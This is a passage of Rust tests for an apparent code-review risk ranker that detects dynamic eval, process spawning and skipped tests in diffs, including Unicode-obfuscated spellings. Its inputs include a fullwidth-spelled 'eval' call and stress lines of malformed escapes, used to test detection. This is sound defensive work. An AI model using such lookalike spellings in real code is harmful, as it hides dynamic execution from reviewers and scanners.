        assert!(listed.contains(&(S::ProcessSpawn, 34)), "the released item");
        assert!(
            listed.contains(&(S::TestSkipped, 35)),
            "the other signal's first item"
        );
        assert!(
            !listed.contains(&(S::TestSkipped, 36)),
            "the stated limit: a later place of a shown signal"
        );
        let plain = crate::rank::RankedFile::scored(&file(false));
        assert_eq!(ranked.score, plain.score);
        assert_eq!(ranked.signals, plain.signals);
        for signal in [S::DynamicEval, S::ProcessSpawn, S::TestSkipped] {
            assert!(
                ranked.signals.contains(&crate::RiskSignal::Code(signal)),
                "{signal:?}"
            );
        }
    }

    /// The reference that is not this reading: `fixtures/unicode/ki394-reference.tsv`, printed by
    /// `scripts/ki394_reference.py` with Python 3.15.2's `ast` and node v24.22.1. Each row says
    /// whether the language's reader reaches the token's name in the line, and the item owed:
    /// where nothing stands beside the token, exactly the reader's answer; beside it a stated
    /// limit decides, from the reader's answer for the twin without the neighbour (KI-379, and
    /// KI-395 and the plain reading's false items, which the second reading never takes away:
    /// the script's header says each rule); and wherever the 0.11.2 candidate reports the item
    /// (the floor: the reading only adds). This build is never asked there.
    #[test]
    fn the_second_reading_reports_what_the_interpreters_read() {
        let table = include_str!(concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/../../fixtures/unicode/ki394-reference.tsv"
        ));
        let mut lines = table.lines();
        assert!(lines.next().is_some_and(|head| {
            head.contains("CPython 3.15.2")
                && head.contains("node v24.22.1")
                && head.contains("floor: deep-diff-forge 0.11.2")
        }));
        let (mut rows, mut wrong, mut spelled_read) = (0, Vec::new(), 0);
        for row in lines.filter(|l| !l.starts_with('#')) {
            let field: Vec<&str> = row.split('\t').collect();
            let [
                language,
                side,
                line,
                _token,
                signal,
                reader,
                class,
                owed,
                released,
            ] = field[..]
            else {
                panic!("a row of nine fields: {row}");
            };
            let line = json_string(line);
            let path = match language {
                "python" => "src/a.py",
                "typescript" => "src/a.ts",
                _ => "src/a.js",
            };
            let side = if side == "old" { Side::Old } else { Side::New };
            let signal = S::ALL
                .into_iter()
                .find(|s| s.label() == signal)
                .expect("a signal");
            let expected = owed == "item";
            assert!(
                class != "none" || released == "item" || expected == (reader == "read"),
                "{row}"
            );
            let got = spelled_items(path, side, &line).contains(&(signal, side, 2));
            if got != expected {
                wrong.push(format!(
                    "{language} {line:?} ({reader}, {class}): reported {got}"
                ));
            }
            if reader == "read" && (!line.is_ascii() || line.contains("\\u")) {
                spelled_read += 1;
            }
            rows += 1;
        }
        assert!(
            wrong.is_empty(),
            "{} rows of {rows} differ:\n{}",
            wrong.len(),
            wrong.join("\n")
        );
        assert!(
            rows > 1000 && spelled_read > 400,
            "{rows} rows, {spelled_read} spelled and read"
        );
    }

    /// A JSON string as the reference table writes a line (`json.dumps`, ASCII only).
    fn json_string(quoted: &str) -> String {
        let inner = quoted
            .strip_prefix('"')
            .and_then(|q| q.strip_suffix('"'))
            .expect("quoted");
        let mut out = String::new();
        let mut chars = inner.chars();
        let mut pending_high: Option<u32> = None;
        while let Some(c) = chars.next() {
            if c != '\\' {
                out.push(c);
                continue;
            }
            match chars.next().expect("an escape") {
                'u' => {
                    let hex: String = chars.by_ref().take(4).collect();
                    let unit = u32::from_str_radix(&hex, 16).expect("hex");
                    if (0xD800..0xDC00).contains(&unit) {
                        pending_high = Some(unit);
                    } else if let Some(high) = pending_high.take() {
                        let point = 0x10000 + ((high - 0xD800) << 10) + (unit - 0xDC00);
                        out.push(char::from_u32(point).expect("a character"));
                    } else {
                        out.push(char::from_u32(unit).expect("a character"));
                    }
                }
                'n' => out.push('\n'),
                't' => out.push('\t'),
                other => out.push(other),
            }
        }
        out
    }

    /// Vesper's condition 6: a fixed linear bound on hostile lines. Time: each line's cost at two
    /// sizes sixteen times apart ([`growth`]) up to 1.3 MiB, for a line of fold characters
    /// spelling calls, a line of the character with the longest fold (`Ⅷ`, three bytes to
    /// four letters), and a line of dense malformed JavaScript escapes. Memory: the reading's own
    /// retained-buffer capacity count ([`crate::spelled`]'s `bytes_peak`, not an allocator's or
    /// the process's peak) stays within four bytes for each byte of the line, as its
    /// documentation says, on those three lines and on a line that folds nothing (`é` repeated:
    /// its buffers are counted from their allocation).
    #[test]
    fn hostile_second_reading_lines_rank_in_linear_time_and_bounded_memory() {
        const SIZE: usize = 1_363_148; // 1.3 MiB
        let units = [
            ("src/a.py", "r = \u{ff45}val(y); "),
            ("src/a.py", "\u{2167}"),
            ("src/a.js", "\\u{\\u00\\u{110000}\\\\u0065\\u{}\\u0065"),
        ];
        let costs = within_deadline(move || {
            units.map(|(path, unit)| {
                let cost = growth(SIZE, |bytes| {
                    let line = unit.repeat((bytes / unit.len()).max(1));
                    let patch =
                        format!("--- a/{path}\n+++ b/{path}\n@@ -2,2 +2,3 @@\n \n+{line}\n \n");
                    let files = parse(&patch).unwrap();
                    move || assert_eq!(crate::rank(&files).len(), 1)
                });
                (format!("{path}: {unit:?} repeated"), cost)
            })
        });
        for (line, cost) in costs {
            cost.assert_linear(&line);
        }
        for (path, unit) in units.into_iter().chain([("src/a.py", "\u{e9}")]) {
            let line = unit.repeat(SIZE / unit.len());
            let file = added(path, &[line.as_str()]);
            let _ = crate::spelled::bytes_peak();
            let _ = file_evidence(&file);
            let peak = crate::spelled::bytes_peak();
            assert!(peak > 0, "{path}: the second reading read the line");
            assert!(
                peak <= 4 * line.len(),
                "{path}: {unit:?}: the second reading's buffers held {peak} bytes for a line of {}",
                line.len()
            );
        }
    }
}
